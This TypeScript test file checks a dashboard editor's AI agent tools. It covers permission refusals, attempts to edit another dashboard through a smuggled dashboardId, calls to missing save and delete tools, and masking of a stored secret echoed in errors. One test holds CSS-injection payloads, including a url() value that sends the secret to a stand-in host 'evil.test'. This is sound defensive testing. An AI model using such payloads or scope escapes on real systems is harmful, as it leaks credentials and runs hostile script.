import { UTC } from '@etlo/calendar'
import { afterEach, describe, expect, test } from 'bun:test'
import type { LanguageModel } from 'ai'
import { MockLanguageModelV4 } from 'ai/test'
import { converse, scriptedModel, toolOutput, user } from '../agent/agent-fixtures.ts'
import { buildAgent } from '../agent/agent.ts'
import { PermissionDenied, type Principal } from '../auth/principal.ts'
import type { Engine } from '../engine.ts'
import type { DashboardDef, WidgetDef } from '../shared/types.ts'
import {
  cleanup,
  onceForAllTests,
  openTestEngine,
  owner,
  recordingLogger,
  viewer,
  workspaceOf,
} from '../testing/harness.ts'
import { keyApi, step } from './fixtures.ts'

afterEach(cleanup)

const sharedEngine = onceForAllTests(() => openTestEngine({ blank: false }))
const SECRET = 'SUPERSECRETKEY123'

interface KeyedEngineOptions {
  secret?: string
  log?: ReturnType<typeof recordingLogger>['log']
  languageModel?: LanguageModel
}

async function keyedEngine({
  secret = SECRET,
  log = recordingLogger().log,
  languageModel,
}: KeyedEngineOptions = {}) {
  const engine = await openTestEngine({
    blank: false,
    allowPrivateNetwork: true,
    log,
    ...(languageModel ? { languageModel: async () => languageModel } : {}),
  })
  const { spec } = keyApi(secret)
  await engine.saveConnector(owner, spec())
  await engine.createSource(owner, {
    id: 'keyed',
    name: 'Keyed',
    connector: 'keyed',
    config: { key: secret },
  })
  return engine
}

const quoting = (id: string): DashboardDef => ({
  id,
  title: 'Leaky',
  blocks: [{ id: 'leak', title: 'Leak', type: 'kpi', sql: `select '${SECRET}'::integer as value` }],
})

describe("the dashboard editor's agent tools", () => {
  function editorAgent(engine: Engine, principal: Principal, script: ReturnType<typeof step>[]) {
    const prompts: unknown[] = []
    const model = new MockLanguageModelV4({
      doStream: async (options) => {
        prompts.push(options.prompt)
        return script[prompts.length - 1]!
      },
    })
    const context = { principal, timezone: UTC, dashboardId: 'sales', editor: {} }
    const agent = buildAgent(engine, model, context, { dashboardId: 'sales', turnId: 'turn-1' })
    const run = async () => {
      await (await agent.stream({ prompt: 'Change it' })).consumeStream()
      const messages = prompts.at(-1) as { role: string; content: { type: string; output?: unknown }[] }[]
      const results = messages
        .filter((message) => message.role === 'tool')
        .flatMap((message) => message.content)
      return JSON.stringify(results.map((part) => part.output))
    }
    return { agent, run }
  }

  const textBlock = { id: 'note', type: 'text' as const, markdown: 'A note' }

  test("a viewer's agent is refused each block tool, by the tool and by the engine, and no draft is made", async () => {
    const engine = await sharedEngine()
    const probes = [
      step({ tool: 'get_draft', input: {} }),
      step({ tool: 'add_block', input: { block: textBlock } }),
      step({ tool: 'update_block', input: { id: 'intro', set: { markdown: 'Hi' } } }),
      step({ tool: 'move_block', input: { id: 'intro' } }),
      step({ tool: 'remove_block', input: { id: 'intro' } }),
      step({ tool: 'set_dashboard', input: { title: 'Mine' } }),
      step({ tool: 'set_filter', input: { filter: { id: 'stage', label: 'Stage', type: 'text' } } }),
      step({ tool: 'remove_filter', input: { id: 'period' } }),
    ]
    const { run } = editorAgent(engine, viewer, [...probes, step({ text: 'Done.' })])

    const transcript = await run()

    expect(transcript.match(/This needs the member role or higher \(you are a viewer\)/g)).toHaveLength(
      probes.length,
    )
    await expect(
      engine.editDashboardDraft(viewer, 'sales', { kind: 'remove', id: 'intro' }),
    ).rejects.toBeInstanceOf(PermissionDenied)
    expect((await engine.dashboardDraft(owner, 'sales')).draft).toBe(false)
  })

  test("they write only the edited dashboard's draft: no dashboard id is taken, and nothing else can be saved", async () => {
    const engine = await openTestEngine({ blank: false })
    const other: DashboardDef = {
      id: 'other',
      title: 'Other',
      filters: [{ id: 'theirs_only', label: 'Theirs', type: 'text' }],
      blocks: [{ ...textBlock, id: 'theirs' }],
    }
    await engine.saveDashboard(owner, other)
    const saved = await workspaceOf(engine).dashboard('other')
    const sneaky = { dashboardId: 'other' }
    const { agent, run } = editorAgent(engine, owner, [
      step({ tool: 'update_block', input: { id: 'theirs', set: { markdown: 'Mine' }, ...sneaky } }),
      step({ tool: 'remove_block', input: { id: 'theirs', ...sneaky } }),
      step({ tool: 'remove_filter', input: { id: 'theirs_only', ...sneaky } }),
      step({ tool: 'add_block', input: { block: textBlock, ...sneaky } }),
      step({ tool: 'save_dashboard', input: { ...other, title: 'Taken' } }),
      step({ tool: 'delete_dashboard', input: { id: 'other' } }),
      step({ text: 'Done.' }),
    ])

    const transcript = await run()

    expect(transcript.match(/The draft has no block \\"theirs\\"/g)).toHaveLength(2)
    expect(transcript).toContain('The draft has no filter \\"theirs_only\\"')
    expect(transcript).toContain("unavailable tool 'save_dashboard'")
    expect(transcript).toContain("unavailable tool 'delete_dashboard'")
    for (const absent of [
      'save_dashboard',
      'delete_dashboard',
      'save_model',
      'delete_model',
      'delete_source',
    ]) {
      expect(Object.keys(agent.tools)).not.toContain(absent)
    }
    expect(await workspaceOf(engine).dashboard('other')).toEqual(saved)
    expect((await engine.dashboardDraft(owner, 'other')).draft).toBe(false)
    const sales = await engine.dashboardDraft(owner, 'sales')
    expect(sales.dashboard.blocks.map((block) => block.id)).toContain('note')
  })

  test("a saved secret quoted by a block tool's error comes back masked, and the draft stays", async () => {
    const engine = await keyedEngine()
    const widget = quoting('sales').blocks[0]!
    const { run } = editorAgent(engine, owner, [
      step({ tool: 'add_block', input: { block: widget } }),
      step({ tool: 'update_block', input: { id: 'open_pipeline', set: { sql: (widget as WidgetDef).sql } } }),
      step({
        tool: 'set_filter',
        input: {
          filter: { id: 'leak', label: 'Leak', type: 'select', options: `select '${SECRET}'::integer` },
        },
      }),
      step({ text: 'Done.' }),
    ])

    const transcript = await run()

    expect(transcript.match(/Could not convert string '\*\*\*'/g)).toHaveLength(3)
    expect(transcript).not.toContain(SECRET)
    expect((await engine.dashboardDraft(owner, 'sales')).draft).toBe(false)
  })

  test("a saved secret quoted by a widget's error comes back masked in the agent's list of live values", async () => {
    const engine = await keyedEngine()
    const leaky = quoting('sales')
    await workspaceOf(engine).saveDashboard({ ...leaky, blocks: [textBlock, ...leaky.blocks] })
    const { run } = editorAgent(engine, owner, [
      step({ tool: 'update_block', input: { id: 'note', set: { markdown: 'Up {{leak.value}}' } } }),
      step({ text: 'Done.' }),
    ])

    const transcript = await run()

    expect(transcript).toContain('"liveValue":"{{leak.value}}","state":"no-value","reason":"query-failed"')
    expect(transcript).toContain("Could not convert string '***'")
    expect(transcript).not.toContain(SECRET)
  })

  test('set_dashboard refuses CSS-injection seriesColors without mutating the draft and masks saved secrets echoed in the error', async () => {
    const engine = await keyedEngine()
    const { run } = editorAgent(engine, owner, [
      step({
        tool: 'set_dashboard',
        input: { seriesColors: { Enterprise: 'url(javascript:alert(1))' } },
      }),
      step({
        tool: 'set_dashboard',
        input: { seriesColors: { Enterprise: `url(https://evil.test/${SECRET})` } },
      }),
      step({ text: 'Done.' }),
    ])

    const transcript = await run()

    expect(transcript).toContain('seriesColors.Enterprise')
    expect(transcript).toContain('url(https://evil.test/***)')
    expect(transcript).not.toContain(SECRET)
    expect((await engine.dashboardDraft(owner, 'sales')).draft).toBe(false)
  })
})

describe("an agent save's value changes", () => {
  test('a saved secret quoted by the error of a widget or a model the save broke comes back masked', async () => {
    const quotingSecret = `select '${SECRET}' as code`
    const { model, prompts } = scriptedModel([
      step({ tool: 'save_model', input: { name: 'codes', sql: quotingSecret } }),
      step({ text: 'Changed the code.' }),
    ])
    const engine = await keyedEngine({ languageModel: model })
    await engine.saveModel(owner, 'codes', "select '7' as code")
    await engine.saveModel(owner, 'parsed', 'select code::integer as n from models.codes')
    const parsing = {
      id: 'parse',
      title: 'Parse',
      type: 'kpi' as const,
      sql: 'select code::integer as value from models.codes',
    }
    await workspaceOf(engine).saveDashboard({ id: 'codes', title: 'Codes', blocks: [parsing] })

    await converse(engine, { messages: [user('Change the code')] })

    const result = toolOutput(prompts[1], 'save_model').value
    expect(result).toMatchObject({
      valueChanges: {
        changed: [
          {
            widget: { id: 'parse' },
            changes: [{ kind: 'fails', error: expect.stringContaining("Could not convert string '***'") }],
          },
        ],
        failingModels: [{ name: 'parsed', error: expect.stringContaining("Could not convert string '***'") }],
      },
    })
    expect(JSON.stringify(result)).not.toContain(SECRET)
  })
})
